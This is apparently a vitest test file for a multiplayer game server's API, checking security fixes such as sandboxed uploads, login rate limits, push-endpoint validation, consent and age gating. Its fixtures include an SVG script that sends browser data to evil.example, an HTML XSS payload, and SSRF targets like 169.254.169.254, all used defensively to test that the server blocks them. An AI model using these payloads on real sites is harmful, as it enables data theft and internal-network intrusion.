import { writeFile } from 'node:fs/promises';
import { CONSENT_VERSION } from '../src/model/consent';
import { BUILTIN_PROFILES } from '../src/model/profiles';
import path from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';

// Before the server's settings are read: the tests name their own client address (X-Forwarded-For), as behind Amvera's proxy.
vi.hoisted(() => {
  process.env.TRUST_PROXY = '1';
});
import { sha256, startTestServer, type TestServer } from './testServer';

let server: TestServer | null = null;
const start = async (admins?: readonly string[]) => (server = await startTestServer(admins));
afterEach(async () => {
  await server?.close();
  server = null;
});

const text = (s: string) => new TextEncoder().encode(s);

describe('Security #1: uploaded files are never a page of the game', () => {
  const SVG = text('<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("//evil.example/"+indexedDB)</script></svg>');
  const HTML = text('<!doctype html><script>alert(document.domain)</script>');

  it('an SVG with a script, uploaded as a picture, comes back sandboxed and as a download', async () => {
    const s = await start();
    const me = await s.account('artist');
    const id = sha256(SVG);
    const put = await s.call('PUT', `/api/assets/${id}`, { token: me.token, body: SVG, headers: { 'Content-Type': 'image/svg+xml' } });
    expect(put.status).toBe(200);
    const got = await fetch(`${s.url}/api/assets/${id}`);
    expect(got.status).toBe(200);
    expect(got.headers.get('x-content-type-options')).toBe('nosniff');
    expect(got.headers.get('content-security-policy')).toContain('sandbox');
    expect(got.headers.get('content-disposition')).toContain('attachment');
    await got.arrayBuffer();
  });

  it('a file already kept under a page type (text/html) is handed out as plain bytes', async () => {
    const s = await start();
    const id = sha256(HTML);
    // As the room's upload over the WebSocket could leave it before the fix: any type the peer named.
    await writeFile(path.join(s.assets.dir, id), HTML);
    await writeFile(path.join(s.assets.dir, id + '.mime'), 'text/html');
    const got = await fetch(`${s.url}/api/assets/${id}`);
    expect(got.headers.get('content-type')).toBe('application/octet-stream');
    expect(got.headers.get('x-content-type-options')).toBe('nosniff');
    expect(got.headers.get('content-disposition')).toContain('attachment');
    await got.arrayBuffer();
  });

  it('the store keeps a page type as plain bytes, whoever names it', async () => {
    const s = await start();
    const id = sha256(HTML);
    await s.assets.put(id, 'text/html', HTML);
    expect((await s.assets.locate(id))?.mime).toBe('application/octet-stream');
    const js = text('self.onfetch=()=>{}');
    await s.assets.put(sha256(js), 'text/javascript', js);
    expect((await s.assets.locate(sha256(js)))?.mime).toBe('application/octet-stream');
  });

  it('pictures, music and fonts keep their type and still open in place', async () => {
    const s = await start();
    const me = await s.account('artist');
    for (const mime of ['image/png', 'image/webp', 'image/gif', 'image/jpeg', 'audio/ogg', 'audio/webm', 'audio/mpeg', 'font/woff2']) {
      const bytes = text(`not really ${mime}`);
      const id = sha256(bytes);
      const put = await s.call('PUT', `/api/assets/${id}`, { token: me.token, body: bytes, headers: { 'Content-Type': mime } });
      expect(put.status, mime).toBe(200);
      const got = await fetch(`${s.url}/api/assets/${id}`);
      expect(got.headers.get('content-type'), mime).toBe(mime);
      expect(got.headers.get('content-disposition'), mime).toBeNull();
      expect(got.headers.get('x-content-type-options'), mime).toBe('nosniff');
      await got.arrayBuffer();
    }
  });
});

describe('Security #3: uploads stop before the disk is full', () => {
  it('PUT /api/assets answers uploadLimit while the volume is nearly full, and takes the file once there is room', async () => {
    const s = await start();
    const me = await s.account('artist');
    const bytes = text('a picture nobody references yet');
    const id = sha256(bytes);
    s.assets.freeBytes = async () => 1024;
    const refused = await s.call('PUT', `/api/assets/${id}`, { token: me.token, body: bytes, headers: { 'Content-Type': 'image/png' } });
    expect(refused.status).toBe(413);
    expect(refused.body.error).toBe('uploadLimit');
    expect(await s.assets.locate(id)).toBeNull();
    s.assets.freeBytes = async () => 50 * 1024 * 1024 * 1024;
    const ok = await s.call('PUT', `/api/assets/${id}`, { token: me.token, body: bytes, headers: { 'Content-Type': 'image/png' } });
    expect(ok.status).toBe(200);
  });
});

describe('Security #5: the admin keeps the name the rights hang on', () => {
  it('an admin cannot rename the account (the name would be free for anyone)', async () => {
    const s = await start(['boss']);
    const boss = await s.account('boss');
    const r = await s.call('POST', '/api/me/username', { token: boss.token, body: { username: 'boss_new', password: 'Long-enough-pass-7' } });
    expect(r.status).toBe(403);
    expect(s.db.user(boss.id)?.username).toBe('boss');
    // Everyone else renames as before.
    const player = await s.account('player');
    const ok = await s.call('POST', '/api/me/username', { token: player.token, body: { username: 'player_new', password: 'Long-enough-pass-7' } });
    expect(ok.status).toBe(200);
  });
});

describe('Security #6: guessing a password from many addresses', () => {
  const from = (ip: string) => ({ 'X-Forwarded-For': ip });
  const login = (s: TestServer, ip: string, password: string) => s.call('POST', '/api/auth/login', { body: { username: 'victim', password }, headers: from(ip) });

  it('after 20 wrong passwords for one name, each address gets only a few more tries; the owner still gets in', async () => {
    const s = await start();
    await s.account('victim', 'Right-pass-2026');
    // Twenty addresses, one guess each: the per-address limit never notices.
    for (let i = 1; i <= 20; i++) expect((await login(s, `203.0.113.${i}`, `guess-${i}`)).status).toBe(401);
    // One more address goes on guessing: three tries, then it waits.
    for (let i = 0; i < 3; i++) expect((await login(s, '198.51.100.7', `more-${i}`)).status).toBe(401);
    const stopped = await login(s, '198.51.100.7', 'more-4');
    expect(stopped.status).toBe(429);
    expect(stopped.body.error).toBe('tooFast');
    // The owner, from an address of their own, is not locked out by someone else's guessing.
    const owner = await login(s, '192.0.2.50', 'Right-pass-2026');
    expect(owner.status).toBe(200);
    expect(typeof owner.body.token).toBe('string');
  });

  it('addresses of one IPv6 /64 count as one', async () => {
    const s = await start();
    await s.account('victim', 'Right-pass-2026');
    let last = 0;
    for (let i = 1; i <= 21; i++) last = (await login(s, `2001:db8:1:2::${i.toString(16)}`, `guess-${i}`)).status;
    // The 21st try of one network in a minute is over the per-address limit of 20.
    expect(last).toBe(429);
  });
});

describe('limitKey', () => {
  it('keeps an IPv4 address and folds an IPv6 one to its /64', async () => {
    const { limitKey } = await import('./api');
    expect(limitKey('203.0.113.9')).toBe('203.0.113.9');
    expect(limitKey('2001:db8:1:2::5')).toBe('2001:db8:1:2::/64');
    expect(limitKey('2001:0db8:0001:0002:aaaa:bbbb:cccc:dddd')).toBe('2001:db8:1:2::/64');
    expect(limitKey('2001:db8::1')).toBe('2001:db8:0:0::/64');
    expect(limitKey('::1')).toBe('0:0:0:0::/64');
  });
});

describe('Security #12: the API answers with the safety headers', () => {
  it('every answer says nosniff and a referrer policy', async () => {
    const s = await start();
    const r = await s.call('GET', '/api/info');
    expect(r.headers.get('x-content-type-options')).toBe('nosniff');
    expect(r.headers.get('referrer-policy')).toBe('strict-origin-when-cross-origin');
  });
});

describe('Security #11: a push subscription points only at a push service', () => {
  const keys = { p256dh: 'p'.repeat(40), auth: 'a'.repeat(16) };

  it('an endpoint a player made up (inside the network, plain HTTP, an unknown host) is refused', async () => {
    const s = await start();
    const me = await s.account('player');
    for (const endpoint of ['http://127.0.0.1:8080/api/admin/announce', 'https://169.254.169.254/latest/meta-data', 'https://evil.example/push', 'https://fcm.googleapis.com.evil.example/x', 'https://fcm.googleapis.com:8443/x']) {
      const r = await s.call('POST', '/api/push/subscribe', { token: me.token, body: { endpoint, keys } });
      expect(r.status, endpoint).toBe(400);
    }
    expect(s.db.pushSubs()).toEqual([]);
  });

  it('the browsers\' own services are taken', async () => {
    const s = await start();
    const me = await s.account('player');
    for (const endpoint of ['https://fcm.googleapis.com/fcm/send/abc', 'https://updates.push.services.mozilla.com/wpush/v2/abc', 'https://wns2-par02p.notify.windows.com/w/?token=abc', 'https://web.push.apple.com/abc']) {
      const r = await s.call('POST', '/api/push/subscribe', { token: me.token, body: { endpoint, keys } });
      expect(r.status, endpoint).toBe(200);
    }
    expect(s.db.pushSubs().length).toBe(4);
  });
});

describe('Security #13: a broken escape in the address is a bad request', () => {
  it('answers 400, not 500', async () => {
    const s = await start();
    const me = await s.account('player');
    expect((await s.call('GET', '/api/resolve/%E0%A4%A')).status).toBe(400);
    expect((await s.call('GET', '/api/users/%E0%A4%A/profile', { token: me.token })).status).toBe(400);
    expect((await s.call('GET', '/api/resolve/player')).status).toBe(200);
  });
});

describe('Security #14: a made-up chat quote is marked as not seen by the server', () => {
  it('the complaint is kept with confirmed: false', async () => {
    const s = await start(['boss']);
    const boss = await s.account('boss');
    const liar = await s.account('liar');
    const victim = await s.account('victim');
    const r = await s.call('POST', '/api/reports', { token: liar.token, body: { text: '', ref: { kind: 'chat', authorId: victim.id, text: 'то, чего никто не писал', room: null } } });
    expect(r.status).toBe(200);
    const list = await s.call('GET', '/api/admin/reports?group=complaints', { token: boss.token });
    const reports = list.body.reports as { target: { kind: string; confirmed?: boolean } }[];
    expect(reports[0]?.target.kind).toBe('chat');
    expect(reports[0]?.target.confirmed).toBe(false);
  });
});

describe('«Удалить аккаунт»', () => {
  it('needs the password, signs out everywhere, and signing in again takes it back', async () => {
    const s = await start(['boss']);
    const me = await s.account('leaver', 'Right-pass-2026');
    expect((await s.call('POST', '/api/me/delete', { token: me.token, body: { password: 'wrong' } })).status).toBe(403);
    const r = await s.call('POST', '/api/me/delete', { token: me.token, body: { password: 'Right-pass-2026' } });
    expect(r.status).toBe(200);
    expect(typeof r.body.deleteAt).toBe('number');
    expect((await s.call('GET', '/api/me', { token: me.token })).status).toBe(401);
    const viewer = await s.account('viewer');
    expect((await s.call('GET', '/api/users/leaver/profile', { token: viewer.token })).status).toBe(404);
    const back = await s.call('POST', '/api/auth/login', { body: { username: 'leaver', password: 'Right-pass-2026' } });
    expect(back.status).toBe(200);
    expect(back.body.restored).toBe(true);
    expect(s.db.user(me.id)?.deleteAt).toBeNull();
  });

  it('is not for the admin', async () => {
    const s = await start(['boss']);
    const boss = await s.account('boss', 'Right-pass-2026');
    expect((await s.call('POST', '/api/me/delete', { token: boss.token, body: { password: 'Right-pass-2026' } })).status).toBe(403);
  });
});

describe('«Правила» + «Согласие»', () => {
  it('no account is made without both ticks; the one made has them', async () => {
    const s = await start();
    const bare = await s.call('POST', '/api/auth/register', { body: { username: 'noticks', password: 'Right-pass-2026', age: 14 } });
    expect(bare.status).toBe(400);
    expect(bare.body.error).toBe('consentNeeded');
    expect(s.db.userByName('noticks')).toBeNull();
    const old = await s.call('POST', '/api/auth/register', { body: { username: 'noticks', password: 'Right-pass-2026', age: 14, consent: CONSENT_VERSION - 1 } });
    expect(old.status).toBe(400);
    const reg = await s.call('POST', '/api/auth/register', { body: { username: 'noticks', password: 'Right-pass-2026', age: 14, consent: CONSENT_VERSION } });
    expect(reg.status).toBe(200);
    expect((reg.body.user as { consent?: number }).consent).toBe(CONSENT_VERSION);
    expect((await s.call('GET', '/api/matias', { token: reg.body.token as string })).status).toBe(200);
  });

  it('an account without it may only read itself, accept, sign out or delete itself', async () => {
    const s = await start();
    const me = await s.account('oldtimer', 'Right-pass-2026');
    s.db.acceptConsent(me.id, 0);
    expect(((await s.call('GET', '/api/me', { token: me.token })).body.user as { consent?: number }).consent).toBe(0);
    const shut = await s.call('GET', '/api/matias', { token: me.token });
    expect(shut.status).toBe(403);
    expect(shut.body.error).toBe('consentNeeded');
    expect((await s.call('GET', '/api/me/notices', { token: me.token })).status).toBe(403);
    expect((await s.call('POST', '/api/me/consent', { token: me.token, body: { version: CONSENT_VERSION - 1 } })).status).toBe(409);
    const ok = await s.call('POST', '/api/me/consent', { token: me.token, body: { version: CONSENT_VERSION } });
    expect(ok.status).toBe(200);
    expect((ok.body.user as { consent?: number }).consent).toBe(CONSENT_VERSION);
    expect((await s.call('GET', '/api/matias', { token: me.token })).status).toBe(200);
  });

  it('withdrawing it = deleting the account, which works before it too', async () => {
    const s = await start();
    const me = await s.account('leaving', 'Right-pass-2026');
    s.db.acceptConsent(me.id, 0);
    expect((await s.call('POST', '/api/me/delete', { token: me.token, body: { password: 'Right-pass-2026' } })).status).toBe(200);
  });
});

describe('age and 18+', () => {
  it('the age is the player\'s own word, said at registration or later', async () => {
    const s = await start();
    const reg = await s.call('POST', '/api/auth/register', { body: { username: 'newbie', password: 'Right-pass-2026', age: 18, consent: CONSENT_VERSION } });
    expect(reg.status).toBe(200);
    expect((reg.body.user as { age?: number }).age).toBe(18);
    const me = await s.account('silent');
    expect(((await s.call('GET', '/api/me', { token: me.token })).body.user as { age?: number | null }).age).toBeNull();
    expect((await s.call('PUT', '/api/me/age', { token: me.token, body: { age: 16 } })).status).toBe(400);
    const set = await s.call('PUT', '/api/me/age', { token: me.token, body: { age: 14 } });
    expect((set.body.user as { age?: number }).age).toBe(14);
  });

  it('an 18+ subspace is not listed for anyone under 18 or not signed in; its owner and adults see it', async () => {
    const s = await start();
    const owner = await s.account('owner');
    const young = await s.account('young');
    const grown = await s.account('grown');
    s.db.setAge(grown.id, 18);
    const made = await s.call('POST', '/api/subspaces', { token: owner.token, body: { name: 'Клуб', handle: 'night_club', subspace: null } });
    const id = (made.body.subspace as { id: string }).id;
    const stored = s.db.loadSubspace(id)!;
    s.db.saveAccess(id, 'Клуб', { ...stored.accessRecord, access: 'public', adult: true });
    const handles = async (token?: string) => (((await s.call('GET', token ? '/api/subspaces' : '/api/subspaces/public', { token })).body[token ? 'public' : 'subspaces'] ?? []) as { handle: string }[]).map((x) => x.handle);
    expect(await handles()).toEqual([]);
    expect(await handles(young.token)).toEqual([]);
    expect(await handles(grown.token)).toEqual(['night_club']);
    expect(await handles(owner.token)).toEqual(['night_club']);
    expect(((await s.call('GET', '/api/resolve/night_club', { token: young.token })).body as { room: unknown }).room).toBeNull();
    expect(((await s.call('GET', '/api/resolve/night_club', { token: grown.token })).body as { room: { adult?: boolean } | null }).room?.adult).toBe(true);
  });
});

describe('«Мои темпераменты»', () => {
  const temper = (id: string, name = 'Задумчивый') => ({ ...BUILTIN_PROFILES[0]!, id, name: { ru: name, en: name } });

  it('keeps an account own temperaments, at most 16, and only for it', async () => {
    const s = await start();
    const me = await s.account('tempers', 'Right-pass-2026');
    const other = await s.account('stranger', 'Right-pass-2026');
    const put = (id: string, body: unknown, token = me.token) => s.call('PUT', `/api/tempers/${id}`, { token, body });
    expect((await put('own_a1', { temper: temper('own_a1') })).status).toBe(200);
    expect((await put('own_a1', { temper: temper('own_a1', 'Шустрик') })).status).toBe(200);
    const mine = (await s.call('GET', '/api/tempers', { token: me.token })).body.tempers as { id: string; name: { ru: string } }[];
    expect(mine.map((t) => [t.id, t.name.ru])).toEqual([['own_a1', 'Шустрик']]);
    // «Занятия» each from its own temperament are kept.
    const busy = { ...temper('own_a1', 'Шустрик'), parts: { idle: { from: 'butler' }, type: { from: 'nervous' }, read: { from: 'grandpa' }, carry: { from: 'diva' } } };
    expect((await put('own_a1', { temper: busy })).status).toBe(200);
    const kept = ((await s.call('GET', '/api/tempers', { token: me.token })).body.tempers as { parts: Record<string, { from: string }> }[])[0]!;
    expect([kept.parts.type?.from, kept.parts.read?.from, kept.parts.carry?.from]).toEqual(['nervous', 'grandpa', 'diva']);
    expect(((await s.call('GET', '/api/tempers', { token: other.token })).body.tempers as unknown[]).length).toBe(0);
    // Not a built-in's id, not another id than the address, not a long name.
    expect((await put('calm', { temper: temper('calm') })).status).toBe(400);
    expect((await put('own_b1', { temper: temper('own_b2') })).status).toBe(400);
    expect((await put('own_b1', { temper: temper('own_b1', 'я'.repeat(40)) })).status).toBe(400);
    for (let i = 2; i <= 16; i++) expect((await put(`own_n${i}`, { temper: temper(`own_n${i}`) })).status).toBe(200);
    const full = await put('own_n17', { temper: temper('own_n17') });
    expect(full.status).toBe(403);
    expect(full.body.error).toBe('tooManyTempers');
    // Changing one already kept is fine when full; deleting frees a place.
    expect((await put('own_n2', { temper: temper('own_n2', 'Другой') })).status).toBe(200);
    expect((await s.call('DELETE', '/api/tempers/own_n2', { token: me.token })).status).toBe(200);
    expect((await put('own_n17', { temper: temper('own_n17') })).status).toBe(200);
  });
});
